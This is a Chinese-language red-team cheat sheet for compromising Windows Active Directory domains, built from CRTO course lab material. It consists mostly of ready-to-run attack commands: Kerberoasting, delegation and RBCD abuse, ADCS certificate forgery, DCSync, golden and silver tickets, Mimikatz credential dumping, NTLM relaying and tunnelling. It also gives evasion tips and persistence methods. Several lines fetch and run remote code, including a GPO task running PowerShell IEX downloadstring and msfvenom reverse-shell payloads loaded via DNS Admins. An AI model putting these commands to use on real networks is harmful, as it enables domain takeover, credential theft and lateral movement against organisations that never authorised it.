# 域统治与内网攻防

> 整合 CRTO I Ch12, 16, 18, 19, 21, 22, 23, 24 + 个人红队笔记

---

## 域侦察（Domain Reconnaissance）

### PowerView 常用命令

```powershell
# 域信息
Get-Domain                                    # 获取域对象
Get-DomainController                          # 获取域控制器
Get-ForestDomain                              # 获取森林所有域
Get-DomainPolicyData                          # 获取域密码策略
Get-DomainTrust                               # 获取域信任关系

# 用户与组
Get-DomainUser -Identity <user> -Properties DisplayName, MemberOf
Get-DomainGroup | where Name -like "*Admins*"
Get-DomainGroupMember -Identity "Domain Admins"

# 计算机
Get-DomainComputer -Properties DnsHostName
Get-DomainOU -Properties Name

# GPO
Get-DomainGPO -Properties DisplayName
Get-DomainGPOLocalGroup | select GPODisplayName, GroupName
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators

# ACL
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? {
  $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl"
}

# 用户 SPN 枚举
Get-DomainUser -LDAPFilter "(servicePrincipalName=*)" | select serviceprincipalname, samaccountname
Get-DomainUser -SPN | select samaccountname, serviceprincipalname

# 本地管理员访问
Find-LocalAdminAccess                          # 扫描我们用户的本地管理权限
Find-DomainShare                               # 列出域共享
```

### SharpView（C# 移植版）

```bash
beacon> execute-assembly SharpView.exe <PowerView命令>
```

### ADSearch（自定义 LDAP 搜索）

```bash
# 搜索所有用户
beacon> execute-assembly ADSearch.exe --search "objectCategory=user"

# 搜索特定组
beacon> execute-assembly ADSearch.exe --search "(&(objectCategory=group)(cn=MS SQL Admins))" --attributes cn,member

# JSON 输出
beacon> execute-assembly ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes dnshostname,samaccountname,msds-allowedtodelegateto --json
```

---

## 用户模拟（User Impersonation）

### Pass the Hash（哈希传递）

```bash
# Beacon pth 命令（需提升权限）
beacon> pth DEV\jking <NTLM_HASH>

# 验证访问
beacon> ls \\web.dev.cyberbotic.io\c$
```

**OPSEC 检测点：**
- 对 LSASS 的读写句柄（AccessMask: 0x1038）
- 命令行日志中 `echo ... > \\\\.\\pipe\\...` 模式

### Pass the Ticket（票据传递）

```bash
# 1. 创建空白登录会话
beacon> execute-assembly Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe

# 2. 将 TGT 传入新 LUID
beacon> execute-assembly Rubeus.exe ptt /luid:<LUID> /ticket:<base64_ticket>

# 3. 模拟该进程令牌
beacon> steal_token <PID>

# 4. 访问目标
beacon> ls \\web.dev.cyberbotic.io\c$
```

**OPSEC 优化：**
```bash
# 使用真实凭据信息而非随机值
beacon> execute-assembly Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:DEV /username:bfarmer /password:FakePass
```

### Overpass the Hash（哈希超传）

```bash
# 使用 NTLM 哈希请求 TGT（RC4 加密，OPSEC 注意）
beacon> execute-assembly Rubeus.exe asktgt /user:jking /ntlm:<HASH> /nowrap

# 使用 AES256 哈希（更好的 OPSEC）
beacon> execute-assembly Rubeus.exe asktgt /user:jking /aes256:<HASH> /nowrap

# OPSEC 优化
beacon> execute-assembly Rubeus.exe asktgt /user:jking /aes256:<HASH> /domain:DEV /opsec /nowrap
```

**OPSEC 关键点：**
- RC4 (0x17) 被视为遗留加密，产生 4768 事件
- AES256 (0x12) 更隐蔽，与正常 TGT 请求几乎无法区分
- Rubeus 从异常进程生成 Kerberos 流量（通常仅 LSASS）

### 令牌模拟（Token Impersonation）

```bash
# 列出进程找到目标用户
beacon> ps
# PID    PPID   Name        User
# 5536   1620   mmc.exe     DEV\jking

# 窃取令牌
beacon> steal_token 5536

# 放弃模拟
beacon> rev2self
```

**令牌存储（Token Store，CS 4.8+）：**
```bash
# 窃取并存储
beacon> token-store steal <PID>

# 列出存储的令牌
beacon> token-store list

# 移除/清空
beacon> token-store remove <id>
beacon> token-store flush
```

### Make Token（明文密码）

```bash
beacon> make_token DEV\jking Password123
```

**底层：** LogonUserA API（LOGON32_LOGON_NEW_CREDENTIALS）
**检测：** Event ID 4624, LogonType 9

---

## Kerberos 深入

### Kerberos 协议要点

- **KDC**（Key Distribution Center）= AS（Authentication Service）+ TGS（Ticket Granting Service）
- **TGT**（Ticket Granting Ticket）：用户初始认证票据
- **TGS**（Ticket Granting Service Ticket）：访问特定服务的票据
- **SPN**（Service Principal Name）：服务实例的唯一标识符
- 加密类型：RC4 (0x17)，AES128 (0x11)，AES256 (0x12)

### Kerberoasting

```bash
# 自动 Kerberoast 所有 SPN 账户
beacon> execute-assembly Rubeus.exe kerberoast /simple /nowrap

# 选择性 Kerberoast（避免蜜罐检测）
beacon> execute-assembly Rubeus.exe kerberoast /user:mssql_svc /nowrap

# 离线破解
hashcat -m 13100 hashes.kerberoast wordlist.txt -r /usr/share/hashcat/rules/best64.rule --force
john --format=krb5tgs --wordlist=wordlist hashes.kerberoast
```

**OPSEC：** 蜜罐账户带"虚假"SPN → 生成异常 4769 事件 → 先枚举候选者再选择性 Kerberoast

### ASREP Roasting

```bash
# 查找未启用 Kerberos 预身份验证的用户
Get-DomainUser -PreauthNotRequired

# 请求 AS-REP
beacon> execute-assembly Rubeus.exe asreproast /nowrap

# 离线破解
hashcat -m 18200 hashes.asreproast wordlist.txt --force
```

**检测：** RC4 加密 + 预认证类型为 0 的 4768 事件

### 无约束委派（Unconstrained Delegation）

```bash
# 查找配置了无约束委派的计算机
Get-DomainComputer -Unconstrained

# 在已入侵的无约束委派计算机上监控 TGT
beacon> execute-assembly Rubeus.exe monitor /targetuser:DC-2$ /interval:10

# 强制域控制器认证（SpoolSample）
beacon> execute-assembly SpoolSample.exe dc-2.dev.cyberbotic.io web.dev.cyberbotic.io

# 提取捕获的 TGT
beacon> execute-assembly Rubeus.exe dump /luid:<LUID> /service:krbtgt /nowrap
```

### 约束委派（Constrained Delegation）

```bash
# 查找约束委派配置
beacon> execute-assembly ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes dnshostname,msds-allowedtodelegateto --json

# 提取目标计算机 TGT
beacon> execute-assembly Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# 执行 S4U2Self + S4U2Proxy
beacon> execute-assembly Rubeus.exe s4u /impersonateuser:nlamb /msdsspn:cifs/dc-2.dev.cyberbotic.io /user:sql-2$ /ticket:<TGT> /nowrap

# 导入票据并模拟
beacon> execute-assembly Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:DEV /username:nlamb /password:FakePass /ticket:<TGS>
beacon> steal_token <PID>
```

### 备用服务名称（Alternate Service Name）

**关键原理：** SPN 不参与票据验证，票据中 SPN 信息未加密，可任意修改

```bash
# 请求 CIFS 服务票据，修改为 LDAP
beacon> execute-assembly Rubeus.exe s4u /impersonateuser:nlamb /msdsspn:cifs/dc-2.dev.cyberbotic.io /altservice:ldap /user:sql-2$ /ticket:<TGT> /nowrap

# 使用 LDAP 票据执行 DCSync
beacon> dcsync dev.cyberbotic.io DEV\krbtgt
```

### S4U2Self 滥用

```bash
# 使用计算机 TGT 通过 S4U2Self 获取管理员服务票据
beacon> execute-assembly Rubeus.exe s4u /impersonateuser:nlamb /self /altservice:cifs/dc-2.dev.cyberbotic.io /user:dc-2$ /ticket:<TGT> /nowrap

# 导入票据并访问
beacon> steal_token <PID>
beacon> ls \\dc-2.dev.cyberbotic.io\c$
```

### 基于资源的约束委派（RBCD）

```bash
# 1. 查找对目标计算机有 WriteProperty 权限的主体
beacon> powershell Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? {
  $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl"
}

# 2. 创建假计算机账户（或使用已有的）
beacon> execute-assembly StandIn.exe --computer EvilComputer --make

# 3. 获取 SID
beacon> powershell Get-DomainComputer -Identity EvilComputer -Properties objectsid

# 4. 设置 msDS-AllowedToActOnBehalfOfOtherIdentity
beacon> powershell Set-DomainObject -Identity "dc-2" -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity'=$rsdb}

# 5. 提取 WKSTN-2$ TGT 并执行 S4U
beacon> execute-assembly Rubeus.exe s4u /user:WKSTN-2$ /impersonateuser:nlamb /msdsspn:cifs/dc-2.dev.cyberbotic.io /ticket:<TGT> /nowrap

# 6. 清理
beacon> powershell Get-DomainComputer -Identity dc-2 | Set-DomainObject -Clear msDS-AllowedToActOnBehalfOfOtherIdentity
```

### 影子凭据（Shadow Credentials）

```bash
# 列出已有密钥
beacon> execute-assembly Whisker.exe list /target:dc-2$

# 添加新密钥
beacon> execute-assembly Whisker.exe add /target:dc-2$

# 使用证书请求 TGT
beacon> execute-assembly Rubeus.exe asktgt /user:dc-2$ /certificate:<base64_cert> /password:"<pass>" /nowrap

# 清理
beacon> execute-assembly Whisker.exe remove /target:dc-2$ /deviceid:<ID>
```

### Kerberos 中继攻击（KrbRelay）

```bash
# 1. 查找可用端口
beacon> execute-assembly CheckPort.exe

# 2. 创建假计算机并执行 RBCD 中继
beacon> execute-assembly KrbRelay.exe -spn ldap/dc-2.dev.cyberbotic.io -clsid 90f18417-f0f1-484e-9d3c-59dceee5dbd8 -rbcd <SID> -port 10

# 3. 获取 EvilComputer TGT 并执行 S4U
# 使用 elevate sve-exe-krb 通过 Kerberos 提权

# 或使用影子凭据方式
beacon> execute-assembly KrbRelay.exe -spn ldap/dc-2.dev.cyberbotic.io -clsid 90f18417-f0f1-484e-9d3c-59dceee5dbd8 -shadowcred -port 10
```

---

## ADCS 攻击（Active Directory Certificate Services）

### 查找证书颁发机构（CA）

```bash
beacon> execute-assembly Certify.exe cas
# Enterprise CA Name     : ca.cyberbotic.io\ca
# Enterprise CA Name     : dc-2.dev.cyberbotic.io\sub-ca
# Cert Chain             : 显示 CA 层次关系
```

### ESC1 — 配置错误的证书模板

**漏洞条件：**
1. `ENROLLEE_SUPPLIES_SUBJECT` 已启用（请求者可提供任意 SAN）
2. 证书用途包含 `Client Authentication`
3. 低权限用户具有注册权限

```bash
# 查找有漏洞的模板
beacon> execute-assembly Certify.exe find /vulnerable

# 为域管理员请求证书
beacon> execute-assembly Certify.exe request /ca:dc-2.dev.cyberbotic.io\sub-ca /template:CustomUser /altname:nlamb

# 保存为 cert.pem 转换为 pfx
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# base64 编码并使用 Rubeus 获取 TGT
base64 -w0 cert.pfx
beacon> execute-assembly Rubeus.exe asktgt /user:nlamb /certificate:<base64> /password:pass123 /nowrap
```

### ESC8 — NTLM 中继到 ADCS HTTP 端点

```bash
# ADCS HTTP 注册端点：http(s)://<hostname>/certsrv

# 使用 ntlmrelayx 中继到 ADCS
sudo proxychains ntlmrelayx.py -t http://dc-2.dev.cyberbotic.io/certsrv/certfnsh.asp -smb2support --adcs --no-http-server
```

**前提条件：**
- PortBender 捕获 445 流量重定向到 8445
- 反向端口转发到 Team Server
- SOCKS 代理供 ntlmrelayx 发送流量

---

## 组策略（Group Policy）

### GPO 枚举

```bash
# PowerView 枚举所有 GPO
beacon> powershell Get-DomainGPO -Properties DisplayName | sort -Property DisplayName

# 应用 GPO 到特定计算机
beacon> powershell Get-DomainGPO -ComputerIdentity wkstn-1

# 通过 Restricted Groups 修改本地管理员
beacon> powershell Get-DomainGPOLocalGroup | select GPODisplayName, GroupName

# 自动交叉引用用户→计算机映射
beacon> powershell Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators | select ObjectName, GPODisplayName, ContainerName, ComputerName | fl
```

### SharpGPOAbuse

```bash
# 添加本地管理员
beacon> execute-assembly SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy"

# 添加计划任务（远程执行）
beacon> execute-assembly SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\Admin --Command "cmd.exe" --Arguments "/c powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://10.1.1.10:80/a'))\"" --GPOName "Vulnerable GPO" --FilterEnabled --TargetDnsName target.domain.com
```

---

## SCCM 攻击

### SCCM 基础

- System Center Configuration Manager（现 Microsoft Endpoint Configuration Manager）
- 用于大规模软件部署、补丁管理、操作系统部署
- 攻击面：网络访问账户（NAA）、客户端推送安装、应用程序部署

### 关键攻击向量

- **网络访问账户（NAA）凭据提取**：NAA 在 SCCM 策略中明文存储，可通过 DPAPI 解密
- **客户端推送安装**：SCCM 服务器使用高权限账户推送客户端 → 凭据获取
- **应用程序部署劫持**：修改部署脚本以执行恶意代码

---

## 域统治（Domain Dominance）

### DCSync 攻击

```bash
# 获取 krbtgt 哈希（黄金票据）
beacon> dcsync dev.cyberbotic.io DEV\krbtgt

# 获取特定用户哈希
beacon> dcsync dev.cyberbotic.io DEV\Administrator
```

**输出：**
- NTLM Hash
- aes256_hmac / aes128_hmac
- des_cbc_md5

### 黄金票据（Golden Ticket）

利用 krbtgt NTLM/AES 哈希伪造 TGT：
```bash
# Mimikatz 黄金票据
mimikatz # kerberos::golden /user:Administrator /domain:dev.cyberbotic.io /sid:S-1-5-21-... /krbtgt:<hash> /id:500 /ptt
```

### 银票（Silver Ticket）

利用服务账户 NTLM 哈希伪造 TGS：
```bash
# Impacket 银票
impacket-ticketer -nthash <ntlm_hash> -domain-sid <sid> -domain <domain> -dc-ip <DC_IP> -spn mssql/ms02.oscp.exam Administrator

export KRB5CCNAME=$PWD/Administrator.ccache
impacket-mssqlclient -k ms02.oscp.exam
```

### 域控提权路径

1. **Kerberoasting** → 破解服务账户 → 查找特权服务账户
2. **无约束委派** → 捕获域管理员 TGT
3. **约束委派** → S4U2Self/S4U2Proxy → DCSync
4. **RBCD** → 修改计算机对象委派配置
5. **ADCS** → ESC1-ESC8 → 获取域管理员证书
6. **GPO 滥用** → 修改 GPO 执行恶意代码
7. **SCCM** → NAA 凭据提取

### 域持久化方法

1. **黄金票据**：krbtgt 哈希持久化，TGT 伪造无限期
2. **Skeleton Key**：域控上安装万能密码
3. **DSRM 后门**：修改目录服务还原模式密码
4. **AdminSDHolder**：修改受保护组的 ACL
5. **SID History**：注入 SID 到用户对象
6. **GPO 计划任务**：在 GPO 中植入定时执行

---

## 域信任与跨域攻击

### 域信任枚举

```bash
# PowerView
beacon> powershell Get-DomainTrust
# SourceName  TargetName  TrustType  TrustAttributes        TrustDirection
# dev.cyber   cyberbotic  WINDOWS    WITHIN_FOREST          Bidirectional
# dev.cyber   studio.com  WINDOWS    FOREST_TRANSITIVE      Inbound

# 森林信任
beacon> powershell Get-ForestDomain
```

### 跨域 Kerberos 攻击

```bash
# 获取跨域 TGT
beacon> execute-assembly Rubeus.exe asktgt /user:Administrator /domain:cyberbotic.io /aes256:<hash> /nowrap

# 跨域 S4U
beacon> execute-assembly Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:cifs/target.other.domain /user:<user> /ticket:<TGT>

# 使用 inter-realm key
beacon> execute-assembly Rubeus.exe asktgt /user:target_user /domain:target.domain /aes256:<inter_realm_key> /nowrap
```

### 信任类型

| TrustType | 方向 | 传递性 |
|-----------|------|--------|
| WINDOWS_ACTIVE_DIRECTORY | 双向（森林内） | 传递 |
| FOREST_TRANSITIVE | 单向/双向 | 传递 |
| EXTERNAL | 单向/双向 | 不传递 |

---

## LAPS（Local Administrator Password Solution）

### 枚举 LAPS

```bash
# 查找 LAPS 读取权限
beacon> powershell Find-AdmPwdExtendedRights -identity *

# 读取特定计算机的 LAPS 密码
beacon> powershell get-admpwdpassword -computername dc01 | Select password
```

### LAPS 凭据文件

```bash
# 上传 AdmPwd.PS 模块
upload /path/to/AdmPwd.PS

# 导入模块
Import-Module .\AdmPwd.PS.psd1

# 使用 LAPS 密码登录
evil-winrm -i <target_ip> -u administrator -p <LAPS_password> -S
```

---

## NTLM 中继（NTLM Relaying）

### 基础中继

```bash
# Responder 捕获
sudo responder -I tun0

# 触发认证
dir \\192.168.119.2\test

# ntlmrelayx 中继
impacket-ntlmrelayx --no-http-server -smb2support -t <target_ip>
impacket-ntlmrelayx --no-http-server -smb2support -t <target_ip> -c "powershell -enc <encoded_command>"
```

### 通过 Cobalt Strike 中继

```
流程：
1. WinDivert 将 445 重定向到 8445
2. rportfwd 8445 转发到 Team Server:445
3. ntlmrelayx 在 Team Server 上监听并中继
4. SOCKS 代理将响应发回
```

```bash
# PortBender 重定向
beacon> PortBender redirect 445 8445

# Team Server 上启动 ntlmrelayx
sudo proxychains ntlmrelayx.py -t <target_DC> -smb2support -c "<encoded_powershell>"
```

### WebDAV 中继

```bash
# 检测 WebClient 服务
beacon> inline-execute WebClient.o

# 中继到 LDAP（RBCD）
sudo proxychains ntlmrelayx.py -t ldaps://dc-2.dev.cyberbotic.io --delegate-access --no-smb2support --http-port 8888

# 中继到 LDAP（影子凭据）
sudo proxychains ntlmrelayx.py -t ldaps://dc-2.dev.cyberbotic.io --shadow-credentials --no-smb2support --http-port 8888
```

---

## 红队实战笔记

### 红队 OPSEC 关键信息保护

1. **客户特定信息**：员工姓名、角色、基础设施
2. **红队身份信息**：身份、活动、计划、能力、限制
3. **TTPs**：使用的战术、技术和程序
4. **操作系统、云提供商、C2 框架**：避免指纹识别
5. **公有 IP 地址**：蓝队可快速封锁
6. **域名**：网络钓鱼等攻击的核心

### 威胁分析框架

```
谁是对手？→ 目标是什么？→ 使用什么 TTP？→ 获得了哪些关键信息？
→ 将有意愿和能力阻止我们完成运营的对手视为威胁
```

### OPSEC 五步流程

1. **识别关键信息**：红队意图、能力、活动和限制
2. **分析威胁**：识别潜在攻击者及其意图和能力
3. **分析漏洞**：对手获取关键信息的途径
4. **评估风险**：事件发生可能性 × 预期成本
5. **应用对策**：防止检测、提供替代解释、拒绝收集

### C2 设置实战

```bash
# SSH 隧道访问不监听公共服务的 C2 端口
ssh -L 55553:127.0.0.1:55553 root@192.168.0.44

# Apache 代理转发隐藏真实 C2 地址
# 配置具有特定 User-Agent 的 payload
msfvenom -p windows/meterpreter/reverse_http LHOST=tun0 LPORT=80 HttpUserAgent=NotMeterpreter -f exe -o shell.exe

# Apache VirtualHost 配置
<VirtualHost *:80>
    RewriteEngine On
    RewriteCond %{HTTP_USER_AGENT} "^NotMeterpreter$"
    ProxyPass "/" "http://localhost:8080/"
</VirtualHost>
```

---

## 内网渗透实战速查

### 域内枚举及攻击流程

```bash
# 1. 网络扫描
rustscan -t 4000 --tries 3 --ulimit 5000 -a <target_ip> -- -A -T4
enum4linux-ng -t 10 -A -C -u <user> -p/-H <pass/hash> <target_ip>

# 2. 主机枚举
.\winPEASany_ofs.exe log=result.out

# 3. Mimikatz 凭据提取
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords   # 转储所有已登录用户凭据
mimikatz # sekurlsa::tickets          # 显示内存中票据

# 4. Impacket secretsdump
impacket-secretsdump <user>:'<pass>'@<target_ip>

# 5. 域攻击流程
# Kerberoasting → ASREPRoasting → 无约束委派 → 约束委派 → RBCD → DCSync

# 6. 横向移动
netexec smb <target_range> -u <user> -p <pass> --shares
evil-winrm -i <target_ip> -u <user> -p <pass>
impacket-wmiexec <user>:<pass>@<target_ip>
impacket-psexec <user>:<pass>@<target_ip>
```

### 凭据材料类型与利用方式

| 格式 | 利用方法 |
|------|----------|
| 明文密码 | make_token, runas, evil-winrm, impacket |
| NTLM Hash | pth, impacket -hashes, xfreerdp /pth |
| AES256 Hash | Rubeus asktgt (更好的 OPSEC) |
| Kerberos TGT | Rubeus ptt, steal_token |
| Kerberos TGS | Rubeus ptt (访问特定服务) |
| PFX 证书 | Rubeus asktgt, evil-winrm -c -k |

### 横向移动方法汇总

**有用户名密码：**
```bash
evil-winrm -i <ip> -u <user> -p <pass>
impacket-wmiexec <user>:<pass>@<ip>
impacket-psexec <user>:<pass>@<ip>
xfreerdp /u:<user> /d:<domain> /v:<ip> /p:<pass> /cert-ignore
smbclient //<ip>/<share> -U <user>
```

**有 NTLM Hash：**
```bash
evil-winrm -i <ip> -u <user> -H <hash>
impacket-wmiexec -hashes :<hash> <user>@<ip>
impacket-psexec -hashes :<hash> <user>@<ip>
xfreerdp /u:<user> /v:<ip> /pth:<hash> /cert-ignore
```

**有 Kerberos 票据：**
```bash
export KRB5CCNAME=user.ccache
proxychains impacket-psexec -k -no-pass <domain>/<user>@<target>
```

### 隧道与端口转发

**Chisel：**
```bash
# VPS 上（服务端）
./chisel server -p 6666 --reverse

# 目标上（客户端）
chisel.exe client <VPS>:6666 R:socks                      # SOCKS 代理
chisel.exe client <VPS>:6666 R:0.0.0.0:8888:192.168.x.x:22  # SSH 转发
chisel.exe client <VPS>:6666 R:0.0.0.0:33389:192.168.x.x:3389  # RDP 转发
```

**Ligolo-ng：**
```bash
# 服务端
sudo ligolo-proxy -selfcert

# 客户端（目标上）
ligolo-agent.exe -connect <server_ip>:11601 -ignore-cert

# 会话管理
ligolo-ng » session              # 选择代理
ligolo-ng » listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4321 --tcp
ligolo-ng » interface_create --name "evil-cha"
ligolo-ng » tunnel_start --tun evil-cha
ligolo-ng » interface_add_route --name evil-cha --route 192.168.2.0/24
```

**netsh 端口转发：**
```bash
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=<target_ip> connectport=22 connectaddress=<source_ip>
```

### 特殊用户组权限利用

**Server Operators：**
```bash
sc.exe config vss binPath="c:\programdata\payload.exe"
sc.exe stop vss; sc.exe start vss
```

**LAPS_Readers：**
```bash
Import-Module .\AdmPwd.PS.psd1
Find-AdmPwdExtendedRights -identity *
get-admpwdpassword -computername dc01 | Select password
```

**DNS Admins（DLL 劫持）：**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=8085 -f dll -o shell.dll
impacket-smbserver share ./
cmd /c dnscmd localhost /config /serverlevelplugindll \\<attacker_ip>\share\shell.dll
sc.exe stop dns && sc.exe start dns
```

---

## 计划任务凭据解密

```bash
# 凭据文件位置
C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\

# DPAPI 解密流程
beacon> mimikatz dpapi::cred /in:<cred_file>          # 获取主密钥 GUID
beacon> mimikatz !sekurlsa::dpapi                      # 转储缓存的密钥
beacon> mimikatz dpapi::cred /in:<cred_file> /masterkey:<key>  # 解密
```
